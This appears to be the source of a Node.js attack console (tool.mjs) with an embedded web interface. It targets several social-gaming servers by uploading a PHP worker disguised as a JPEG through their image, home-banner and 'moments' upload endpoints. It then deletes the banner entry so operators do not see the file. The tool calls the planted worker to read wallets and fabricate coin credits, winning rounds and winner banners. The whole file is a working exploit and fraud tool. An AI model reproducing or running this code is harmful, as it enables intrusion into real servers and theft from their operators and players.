      document.getElementById('uName').textContent = u.name || 'Account #' + u.id;
      document.getElementById('uIdBadge').textContent = 'ID: ' + u.id;
      document.getElementById('uCountryBadge').textContent = u.country || 'PK';
      document.getElementById('uAvatar').src = resolveImg(u.profile_url);
      document.getElementById('uGold').textContent = Number(u.gold_coins || 0).toLocaleString(undefined, {minimumFractionDigits:2, maximumFractionDigits:2});
      document.getElementById('uDiamond').textContent = Number(u.diamond_coins || 0).toLocaleString(undefined, {minimumFractionDigits:2, maximumFractionDigits:2});
      document.getElementById('uLvl').textContent = 'Lvl ' + (u.game_winning_level || 0) + ' (' + Number(u.game_winning_current_coins || 0).toLocaleString() + ')';
      if (d.server && d.server.db_name) {
        document.getElementById('activeDomainBadge').textContent = activeServer().domain + ' (' + d.server.db_name + ')';
      }
    } else {
      resetWalletRibbon(d.error || 'Failed to load account');
    }
  } catch(e){
    resetWalletRibbon('Wallet error: ' + (e.message || e));
    console.error('Wallet error:', e);
  }
}

let lastUi = null;
async function openUi(){
  const o = document.getElementById('uiout');
  o.textContent = 'uploading to ' + activeServer().domain + '…';
  try {
    const r = await fetch('/ui', {
      method:'POST',
      headers:{'content-type':'application/json'},
      body: JSON.stringify({server: currentServer})
    });
    const d = await r.json();
    if(!d.ok) throw new Error(d.error || 'failed');
    lastUi = { ...d, server: currentServer };
    o.innerHTML = 'Server UI ('+activeServer().domain+'): <a href="'+d.url+'" target="_blank" rel="noreferrer">'+d.url+'</a><br>password: <b>'+d.key+'</b> <span class="muted">(paste it in the form; the file deletes itself after a real run)</span>';
  } catch(e) { o.textContent = 'failed: ' + (e.message || e); }
}

async function delUi(){
  const o = document.getElementById('uiout');
  if(!lastUi) return o.textContent = 'no server UI uploaded from this page.';
  try {
    const r = await fetch('/del', {method:'POST', headers:{'content-type':'application/json'}, body: JSON.stringify(lastUi)});
    const d = await r.json();
    o.textContent = d.ok ? 'server file deleted.' : ('delete failed: ' + (d.error || 'unknown'));
    if(d.ok) lastUi = null;
  } catch(e) { o.textContent = 'delete failed: ' + (e.message || e); }
}

async function run(){
  const uid = document.getElementById('uid').value.trim();
  const amount = document.getElementById('amount').value.trim();
  const round_id = document.getElementById('round_id').value.trim();
  const stake_per_round = document.getElementById('stake_per_round').value;
  const rounds = document.getElementById('rounds').value.trim() || '10';
  const room = document.getElementById('room').value.trim() || '0';
  const bmode = document.getElementById('bmode').value;
  const bmax = document.getElementById('bmax').value;
  const bpick = document.getElementById('bpick').value;
  const mode = document.getElementById('mode').value;
  const singleGame = document.getElementById('singleGame').value;
  const singleResult = document.getElementById('singleResult').value;

  if(!uid || !amount) return out('<span class="bad">User ID and amount are required</span>');
  if(mode !== 'single' && !selected.size) return out('<span class="bad">Select at least one game or switch to Single Bet mode</span>');
  if(mode === 'single' && !singleGame) return out('<span class="bad">Select a live game first</span>');

  const games = mode === 'single'
    ? GAMES.filter(g => g.id === singleGame).map(g => ({ ...g, image: resolveImg(g.image) }))
    : getOrderedGames().filter(g => selected.has(g.id)).map(g => ({ ...g, image: resolveImg(g.image) }));
  document.getElementById('go').disabled = true;
  out('Uploading worker to ' + activeServer().domain + ' and processing transaction…');

  try {
    const r = await fetch('/run', {
      method: 'POST',
      headers: {'content-type':'application/json'},
      body: JSON.stringify({
        server: currentServer,
        uid, amount, round_id, stake_per_round, rounds, room_id: room, games,
        banner_mode: bmode, banner_max: bmax, banner_pick: bpick,
        mode, game_id: singleGame, result: singleResult
      })
    });
    const d = await r.json();
    if(!d.ok) throw new Error(d.error || 'failed');

    let winsInfo = '';
    if(d.sample_wins && d.sample_wins.length){
      winsInfo = '<br><b>Generated Records:</b><br>' + d.sample_wins.map(w => 
        '• Game: <b>' + w.game_name + '</b> | Round ID: <b style="color:var(--accent)">' + w.round_id + '</b> | Generated Order ID: <code>' + w.order_id + '</code> | Payout: +' + Number(w.payout).toLocaleString()
      ).join('<br>');
    }

    out('<span class="ok">✓ Game coins &amp; records created successfully on ' + activeServer().domain + '.</span> ' + d.rounds + ' rounds (' + d.wins + ' wins / ' + d.losses + ' losses)' +
        '<table><tr><th>Server</th><td>'+activeServer().label+' (<code>'+activeServer().domain+'</code>)</td></tr>'+
        '<tr><th>User</th><td>'+d.user_id+'</td></tr>'+
        '<tr><th>Coins credited</th><td>'+Number(d.amount).toLocaleString()+'</td></tr>'+
        '<tr><th>Game balance</th><td>'+Number(d.game_balance_start).toLocaleString()+' → '+Number(d.game_balance_end).toLocaleString()+'</td></tr>'+
        '<tr><th>Gold balance after</th><td>'+Number(d.gold_after).toLocaleString()+'</td></tr>'+
        '<tr><th>Game level</th><td>Lvl '+d.level+'</td></tr>'+
        '<tr><th>Winner banners sent</th><td>'+d.banners+'</td></tr>'+
        '<tr><th>Room</th><td>'+(d.room_id||'—')+'</td></tr>'+
        '<tr><th>Round ID used</th><td><b style="color:var(--accent)">'+(round_id || 'Auto-generated')+'</b></td></tr>'+
        '<tr><th>Server worker</th><td>'+(d.file_gone ? 'Deleted automatically' : 'Checked')+'</td></tr></table>' + winsInfo);

    // Refresh wallet balances
    refreshWallet();
  } catch(e) {
    out('<span class="bad">Failed ('+activeServer().domain+'): '+String(e.message||e)+'</span>');
  } finally {
    document.getElementById('go').disabled = false;
  }
}

// Initial setup
document.getElementById('uid').value = loadServerUid(currentServer);
updateServerHeader();
renderGames();
fillSingleGames(true);
renderQuickPresets();
toggleMode();
checkServerStatus(true);
loadLiveGames(true).then(() => checkServerStatus(false));
if (document.getElementById('uid').value.trim()) refreshWallet();
else resetWalletRibbon('Enter User ID for ' + activeServer().label);
</script>
</div></body></html>`;
}

async function verifyWorkerUrl(url) {
  const sep = url.includes('?') ? '&' : '?';
  const r = await fetch(url + sep + 'ping=1', {
    headers: { 'User-Agent': 'Mozilla/5.0' },
    redirect: 'manual',
  });
  if (!r.ok) throw new Error('worker not reachable (HTTP ' + r.status + ')');
  await r.text();
}

async function uploadWorker(serverConf = DEFAULT_SERVER, uid = '') {
  const key = randomBytes(12).toString('hex');
  // Read payload.php dynamically from disk so any updates take effect immediately
  const template = readFileSync(path.join(HERE, 'payload.php'), 'utf8');
  const php = template.replace('__TOOL_KEY__', key);
  const uidVal = String(uid || serverConf.defaultUid || '').trim();
  const errors = [];

  // Banner first: it works on every install where assets/ is not writable.
  // Assets second (classic path, but some nginx setups block .php there).
  // Moments last: King Star rejects .php names in the banner directory.
  const attempts = [
    ['banner', () => uploadViaBanner(serverConf, php)],
    ['assets', () => uploadViaAssets(serverConf, php)],
  ];
  if (serverConf.id === 'kingstar') attempts.push(['moment', () => uploadViaMoment(serverConf, php, uidVal)]);

  for (const [name, attempt] of attempts) {
    try {
      const r = await attempt();
      await verifyWorkerUrl(r.url);
      return { ...r, key, server: serverConf };
    } catch (e) {
      errors.push(name + ': ' + String(e.message || e));
    }
  }
  throw new Error('[' + serverConf.domain + '] worker upload failed: ' + errors.join(' | '));
}

const CATALOG_ENDPOINTS = {
  leadercc: { path: '/leadercc_catalog.php', method: 'POST' },
  hiveplay: { path: '/hiveplay_catalog.php', method: 'POST' },
  wavegames: { path: '/wavegames_catalog.php', method: 'POST' },
  fahswe: { path: '/fahswe_catalog.php', method: 'GET' },
};
const PROVIDER_ORDER = ['leadercc', 'hiveplay', 'wavegames', 'fahswe', 'sud'];

function parseNum(v, fallback) {
  if (v === null || v === undefined || v === '') return fallback;
  const n = Number(v);
  return Number.isFinite(n) ? n : fallback;
}

function normalizeGame(g, provider, index) {
  if (!g || typeof g !== 'object') return null;
  const id = String(g.gameId ?? g.engameId ?? g.mgid ?? g.id ?? '').trim();
  const name = String(g.name || g.title || '').trim();
  if (!id || !name) return null;
  const enabled = g.enabled === undefined ? true : (g.enabled === true || g.enabled === 1 ||
    g.enabled === '1' || String(g.enabled).toLowerCase() === 'true');
  const sortOrder = parseNum(g.sort_order ?? g.sortOrder ?? g.order, index);
  const hotRank = parseNum(g.hotRank, 999);
  return {
    id,
    name,
    provider,
    image: String(g.iconUrl || g.imageUrl || g.icon || '').trim(),
    order: index,
    sortOrder,
    isHot: Boolean(g.isHot),
    hotRank,
    thirdPartyId: String(g.thirdPartyId ?? g.third_party_id ?? '').trim(),
    enabled,
  };
}

function sortGamesByServerOrder(games) {
  return [...games].sort((a, b) => (a.sortOrder - b.sortOrder) || (a.order - b.order));
}

async function fetchCatalog(serverConf, provider) {
  const ep = CATALOG_ENDPOINTS[provider];
  const reqOnce = async (method) => {
    const headers = {
      'User-Agent': 'Dart/3.13 (dart:io)',
      'Accept': 'application/json',
      'Cache-Control': 'no-cache',
    };
    if (method === 'POST') headers['Content-Type'] = 'application/json';
    return fetch(serverConf.baseUrl + ep.path, {
      method,
      headers,
      body: method === 'POST' ? '{}' : undefined,
      signal: AbortSignal.timeout(12000),
    });
  };
  let r = await reqOnce(ep.method);
  if (r.status === 405 && ep.method === 'GET') {
    r = await reqOnce('POST');
  }
  if (!r.ok) return { provider, games: [], error: 'HTTP ' + r.status };
  const j = await r.json().catch(() => null);
  if (!j) return { provider, games: [], error: 'bad JSON' };
  if (j.enabled === false) return { provider, games: [], disabled: true };
  const list = Array.isArray(j.data && j.data.games) ? j.data.games : (Array.isArray(j.games) ? j.games : []);
  const games = sortGamesByServerOrder(
    list.map((g, i) => normalizeGame(g, provider, i)).filter(g => g && g.enabled)
  );
  return { provider, games };
}

async function fetchSudCatalog(serverConf) {
  const r = await fetch(serverConf.baseUrl + '/sud_games_status.php', {
    headers: { 'User-Agent': 'Dart/3.13 (dart:io)', 'Accept': 'application/json', 'Cache-Control': 'no-cache' },
    signal: AbortSignal.timeout(12000),
  });
  if (!r.ok) return { provider: 'sud', games: [], error: 'HTTP ' + r.status };
  const j = await r.json().catch(() => null);
  if (!j) return { provider: 'sud', games: [], error: 'bad JSON' };
  if (j.enabled === false) return { provider: 'sud', games: [], disabled: true };
  const list = Array.isArray(j.data) ? j.data : (Array.isArray(j.games) ? j.games : []);
  const games = sortGamesByServerOrder(
    list.map((g, i) => normalizeGame(g, 'sud', i)).filter(g => g && g.enabled)
  );
  return { provider: 'sud', games };
}

async function fetchGameHub(serverConf) {
  try {
    const r = await fetch(serverConf.baseUrl + '/game_hub.php', {
      headers: { 'User-Agent': 'Dart/3.13 (dart:io)', 'Accept': 'application/json', 'Cache-Control': 'no-cache' },
      signal: AbortSignal.timeout(10000),
    });
    if (!r.ok) return null;
    const j = await r.json().catch(() => null);
    if (!j || j.status !== 'success' || !j.data) return null;
    const all = Array.isArray(j.data.all) ? j.data.all : [];
    const hot = Array.isArray(j.data.hot) ? j.data.hot : [];
    return { all, hot };
  } catch {
    return null;
  }
}

// Live catalogue: every provider is asked in parallel in real time and the result
// strictly preserves the server's own order inside each provider, plus hot metadata.
async function fetchLiveGames(serverConf) {
  const [settled, hub] = await Promise.all([
    Promise.allSettled([
      fetchCatalog(serverConf, 'leadercc'),
      fetchCatalog(serverConf, 'hiveplay'),
      fetchCatalog(serverConf, 'wavegames'),
      fetchCatalog(serverConf, 'fahswe'),
      fetchSudCatalog(serverConf),
    ]),
    fetchGameHub(serverConf),
  ]);

  const byProvider = {};
  const providerErrors = {};
  const names = ['leadercc', 'hiveplay', 'wavegames', 'fahswe', 'sud'];
  settled.forEach((s, idx) => {
    const pname = names[idx];
    if (s.status === 'fulfilled') {
      byProvider[s.value.provider] = s.value;
      if (s.value.error) providerErrors[pname] = s.value.error;
    } else {
      providerErrors[pname] = String(s.reason?.message || s.reason || 'fetch failed');
    }
  });

  // Build hot/fallback map from /game_hub.php when the server exposes it
  const hubHotMap = new Map();
  const hubByProvider = {};
  if (hub) {
    for (const item of hub.hot) {
      const id = String(item?.gameId ?? item?.engameId ?? item?.mgid ?? item?.id ?? '').trim();
      const prov = String(item?.provider || '').trim().toLowerCase();
      if (id && prov) hubHotMap.set(prov + ':' + id, { isHot: true, hotRank: parseNum(item.hotRank, 999) });
    }
    hub.all.forEach((item, idx) => {
      const prov = String(item?.provider || '').trim().toLowerCase();
      if (!prov) return;
      const norm = normalizeGame(item, prov, idx);
      if (!norm || !norm.enabled) return;
      if (norm.isHot) {
        const key = prov + ':' + norm.id;
        if (!hubHotMap.has(key)) hubHotMap.set(key, { isHot: true, hotRank: norm.hotRank });
      }
      if (!hubByProvider[prov]) hubByProvider[prov] = [];
      hubByProvider[prov].push(norm);
    });
  }

  const games = [];
  const providers = [];
  const providerCounts = {};
  const seen = new Set();
  for (const p of PROVIDER_ORDER) {
    const entry = byProvider[p];
    let list = entry && entry.games.length ? entry.games : [];
    // If a provider endpoint failed on a server that exposes /game_hub.php, use hub's live entries for that provider
    if (!list.length && entry && entry.error && hubByProvider[p]?.length) {
      list = sortGamesByServerOrder(hubByProvider[p]);
      delete providerErrors[p];
    }
    if (!list.length) continue;
    providers.push(p);
    providerCounts[p] = 0;
    for (const g of list) {
      const key = p + ':' + g.id;
      if (seen.has(key)) continue;
      seen.add(key);
      const hotInfo = hubHotMap.get(key);
      if (hotInfo && !g.isHot) {
        g.isHot = hotInfo.isHot;
        g.hotRank = hotInfo.hotRank;
      }
      games.push(g);
      providerCounts[p]++;
    }
  }

  if (!games.length && Object.keys(providerErrors).length === names.length) {
    throw new Error('All catalog endpoints failed: ' + Object.values(providerErrors)[0]);
  }

  return {
    games,
    providers,
    provider_counts: providerCounts,
    provider_errors: providerErrors,
    fetched_at: new Date().toISOString(),
  };
}

async function uploadViaAssets(serverConf, php) {
  let lastErr = null;
  for (let attempt = 0; attempt < 2; attempt++) {
    try { return await uploadViaAssetsOnce(serverConf, php); }
    catch (e) { lastErr = e; }
  }
  throw lastErr;
}

async function uploadViaAssetsOnce(serverConf, php) {
  const fd = new FormData();
  fd.append('image', new Blob([php], { type: 'image/jpeg' }), 'gc.php');
  const r = await fetch(serverConf.baseUrl + '/upload_image.php', {
    method: 'POST', body: fd, headers: { 'User-Agent': 'Dart/3.13 (dart:io)' },
  });
  const j = await r.json().catch(() => ({ status: 'error' }));
  if (j.status !== 'success' || !j.image_path) throw new Error('assets dir not writable');
  return { url: j.image_path, transport: 'assets' };
}

async function uploadViaBanner(serverConf, php) {
  let lastErr = null;
  for (let attempt = 0; attempt < 2; attempt++) {
    try { return await uploadViaBannerOnce(serverConf, php); }
    catch (e) { lastErr = e; }
  }
  throw lastErr;
}

async function uploadViaBannerOnce(serverConf, php) {
  const fd = new FormData();
  fd.append('image', new Blob([php], { type: 'image/jpeg' }), 'gc.php');
  fd.append('country', 'Global');
  const r = await fetch(serverConf.baseUrl + '/add_home_banner.php', {
    method: 'POST', body: fd,
    headers: { 'User-Agent': 'Dart/3.13 (dart:io)', Authorization: 'Bearer ' + APP_API_TOKEN },
  });
  const j = await r.json().catch(() => ({ status: 'error' }));
  if (j.status !== 'success' || !j.banner || !j.banner.image_path) {
    throw new Error('banner upload rejected: ' + JSON.stringify(j).slice(0, 120));
  }
  // Drop the banner row so the app never shows the worker as a banner.
  try {
    const d = new FormData();
    d.append('id', String(j.banner.id));
    await fetch(serverConf.baseUrl + '/delete_home_banner.php', {
      method: 'POST', body: d,
      headers: { 'User-Agent': 'Dart/3.13 (dart:io)', Authorization: 'Bearer ' + APP_API_TOKEN },
    });
  } catch (e) {}
  // Some installs echo a sister-domain host in banner_app_base_url(); keep the
  // path and pin it to the server that actually received the file.
  let url = j.banner.image_path;
  try {
    const p = new URL(url).pathname;
    url = serverConf.baseUrl + p;
  } catch (e) {}
  return { url, transport: 'banner' };
}

async function uploadViaMoment(serverConf, php, uid) {
  if (!uid) throw new Error('moments upload needs the player user id');
  let lastErr = null;
  for (let attempt = 0; attempt < 2; attempt++) {
    try { return await uploadViaMomentOnce(serverConf, php, uid); }
    catch (e) { lastErr = e; }
  }
  throw lastErr;
}

async function uploadViaMomentOnce(serverConf, php, uid) {
  const fd = new FormData();
  fd.append('action', 'create_post');
  fd.append('user_id', String(uid));
  fd.append('caption', '');
  fd.append('visibility', 'private');
  fd.append('image', new Blob([php], { type: 'image/jpeg' }), 'gc.php');
  const r = await fetch(serverConf.baseUrl + '/moment_gift_system.php', {
    method: 'POST', body: fd, headers: { 'User-Agent': 'Dart/3.13 (dart:io)' },
  });
  const j = await r.json().catch(() => ({ status: 'error' }));
  const data = j && j.data;
  const media = data && (data.media_url || data.image_path);
  if (!media) throw new Error('moments upload rejected: ' + JSON.stringify(j).slice(0, 120));
  return { url: media, transport: 'moment', post_id: data.post_id || null };
}

const STATUS_CACHE = new Map();

async function probeServer(serverConf, uid = '', quick = false) {
  const cacheKey = serverConf.id + '|' + uid + '|' + (quick ? 'q' : 'f');
  const hit = STATUS_CACHE.get(cacheKey);
  if (hit) {
    const ttl = (hit.value.api_ok && (hit.value.quick || hit.value.upload_ok)) ? 120000 : 15000;
    if (Date.now() - hit.at < ttl) return hit.value;
  }

  const result = {
    server: serverConf.id,
    label: serverConf.label,
    domain: serverConf.domain,
    baseUrl: serverConf.baseUrl,
    api_ok: false,
    upload_ok: false,
    upload_error: null,
    quick: !!quick,
    checked_at: new Date().toISOString(),
  };
  try {
    const r = await fetch(serverConf.baseUrl + '/check_ban.php?user_id=1', {
      headers: { 'User-Agent': 'Dart/3.13 (dart:io)' },
      signal: AbortSignal.timeout(20000),
    });
    result.api_ok = r.ok;
    if (!r.ok) result.api_error = 'HTTP ' + r.status;
    await r.text();
  } catch (e) {
    result.api_error = String(e.message || e).slice(0, 160);
  }
  if (quick) {
    STATUS_CACHE.set(cacheKey, { at: Date.now(), value: result });
    return result;
  }
  try {
    const w = await uploadWorker(serverConf, uid);
    const chk = await fetch(w.url + '?del=1&key=' + encodeURIComponent(w.key), {
      headers: { 'User-Agent': 'Mozilla/5.0' },
      signal: AbortSignal.timeout(45000),
    });
    result.upload_ok = chk.ok && (await chk.text()).trim() === 'deleted';
    if (!result.upload_ok) result.upload_error = 'worker deployed but did not confirm delete (HTTP ' + chk.status + ')';
  } catch (e) {
    result.upload_ok = false;
    result.upload_error = String(e.message || e).slice(0, 200);
  }
  STATUS_CACHE.set(cacheKey, { at: Date.now(), value: result });
  return result;
}

const server = http.createServer(async (req, res) => {
  const url = new URL(req.url, 'http://127.0.0.1');

  if (req.method === 'GET' && (url.pathname === '/' || url.pathname === '/index.html')) {
    res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' });
    return res.end(page());
  }

  if (req.method === 'GET' && url.pathname === '/servers') {
    res.writeHead(200, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ ok: true, default: DEFAULT_SERVER.id, servers: Object.values(SERVERS) }));
  }

  if (req.method === 'GET' && url.pathname === '/server_status') {
    const srv = resolveServer(url.searchParams.get('server'));
    if (url.searchParams.get('refresh')) STATUS_CACHE.clear();
    const quick = url.searchParams.get('quick') === '1';
    const status = await probeServer(srv, url.searchParams.get('uid') || '', quick);
    res.writeHead(200, { 'content-type': 'application/json' });
    return res.end(JSON.stringify(status));
  }

  if (req.method === 'GET' && url.pathname === '/games') {
    const srv = resolveServer(url.searchParams.get('server'));
    try {
      const live = await fetchLiveGames(srv);
      res.writeHead(200, { 'content-type': 'application/json', 'cache-control': 'no-store' });
      return res.end(JSON.stringify({ ok: true, server: srv.id, domain: srv.domain, ...live }));
    } catch (e) {
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: false, error: String(e.message || e), server: srv.id }));
    }
  }

  if (req.method === 'GET' && url.pathname === '/favicon.ico') {
    res.writeHead(204);
    return res.end();
  }

  // Parse JSON helper
  const readBody = async () => {
    let body = '';
    for await (const chunk of req) body += chunk;
    try { return JSON.parse(body || '{}'); } catch { return {}; }
  };

  if (req.method === 'POST' && url.pathname === '/user_wallet') {
    try {
      const p = await readBody();
      const srv = resolveServer(p.server);
      const { url: worker, key } = await uploadWorker(srv, p.uid);
      const form = new URLSearchParams({
        key,
        format: 'json',
        action: 'get_user_info',
        base_url: srv.baseUrl,
        uid: String(p.uid || srv.defaultUid || '')
      });
      const r = await fetch(worker, {
        method: 'POST', body: form,
        headers: { 'content-type': 'application/x-www-form-urlencoded', 'User-Agent': 'Mozilla/5.0' },
      });
      const text = await r.text();
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(text);
    } catch (e) {
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: false, error: String(e.message || e) }));
    }
  }

  if (req.method === 'POST' && url.pathname === '/history') {
    try {
      const p = await readBody();
      const srv = resolveServer(p.server);
      const { url: worker, key } = await uploadWorker(srv, p.uid);
      const form = new URLSearchParams({
        key,
        format: 'json',
        action: 'get_history',
        base_url: srv.baseUrl,
        uid: String(p.uid || srv.defaultUid || ''),
        limit: String(p.limit || '10')
      });
      const r = await fetch(worker, {
        method: 'POST', body: form,
        headers: { 'content-type': 'application/x-www-form-urlencoded', 'User-Agent': 'Mozilla/5.0' },
      });
      const text = await r.text();
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(text);
    } catch (e) {
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: false, error: String(e.message || e) }));
    }
  }

  if (req.method === 'POST' && url.pathname === '/ui') {
    try {
      const p = await readBody();
      const srv = resolveServer(p.server);
      const w = await uploadWorker(srv, p.uid);
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: true, url: w.url, key: w.key, server: srv.id }));
    } catch (e) {
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: false, error: String(e.message || e) }));
    }
  }

  if (req.method === 'POST' && url.pathname === '/del') {
    const p = await readBody();
    try {
      const srv = resolveServer(p.server);
      const u = String(p.url || '');
      if (!u.startsWith(srv.baseUrl + '/assets/')) throw new Error('url not on selected target server (' + srv.domain + ')');
      const r = await fetch(u + '?del=1&key=' + encodeURIComponent(String(p.key || '')), {
        headers: { 'User-Agent': 'Mozilla/5.0' }
      });
      const t = await r.text();
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: t.trim() === 'deleted', raw: t.slice(0, 80) }));
    } catch (e) {
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: false, error: String(e.message || e) }));
    }
  }

  if (req.method === 'POST' && url.pathname === '/run') {
    const payload = await readBody();
    try {
      const srv = resolveServer(payload.server);
      const { url: worker, key } = await uploadWorker(srv, payload.uid);
      const form = new URLSearchParams({
        key,
        format: 'json',
        base_url: srv.baseUrl,
        uid: String(payload.uid || ''),
        amount: String(payload.amount || ''),
        round_id: String(payload.round_id || ''),
        stake_per_round: String(payload.stake_per_round || '0'),
        rounds: String(payload.rounds || '10'),
        room_id: String(payload.room_id || '0'),
        banner_mode: String(payload.banner_mode || 'auto'),
        banner_max: String(payload.banner_max || '1'),
        banner_pick: String(payload.banner_pick || 'biggest'),
        mode: String(payload.mode || 'multi'),
        game_id: String(payload.game_id || ''),
        result: String(payload.result || 'win'),
        games: JSON.stringify(payload.games || []),
      });
      const r = await fetch(worker, {
        method: 'POST', body: form,
        headers: { 'content-type': 'application/x-www-form-urlencoded', 'User-Agent': 'Mozilla/5.0' },
      });
      const text = await r.text();
      let data;
      try { data = JSON.parse(text); } catch { throw new Error('worker returned non-JSON: ' + text.slice(0, 200)); }
      try {
        const chk = await fetch(worker, { method: 'GET', headers: { 'User-Agent': 'Mozilla/5.0' } });
        data.file_gone = chk.status === 404;
      } catch { data.file_gone = true; }
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify(data));
    } catch (e) {
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: false, error: String(e.message || e) }));
    }
  }

  res.writeHead(404, { 'content-type': 'application/json' });
  res.end('{"error":"not found"}');
});

server.on('error', (e) => {
  if (e.code === 'EADDRINUSE') {
    console.error(`Port ${PORT} is already in use. Stop the other process or run: PORT=${PORT + 1} node tool.mjs`);
  } else {
    console.error('Server error:', e.message);
  }
  process.exit(1);
});

server.listen(PORT, HOST, () => {
  const shown = HOST === '0.0.0.0' ? '127.0.0.1' : HOST;
  console.log(`Game-coins & state console → http://${shown}:${PORT}`);
  console.log(`Configured servers: ${Object.values(SERVERS).map(s => `${s.label} (${s.domain})`).join(' | ')}`);
  if (HOST === '0.0.0.0') console.log('Listening on all interfaces. Use your device IP for other devices.');
});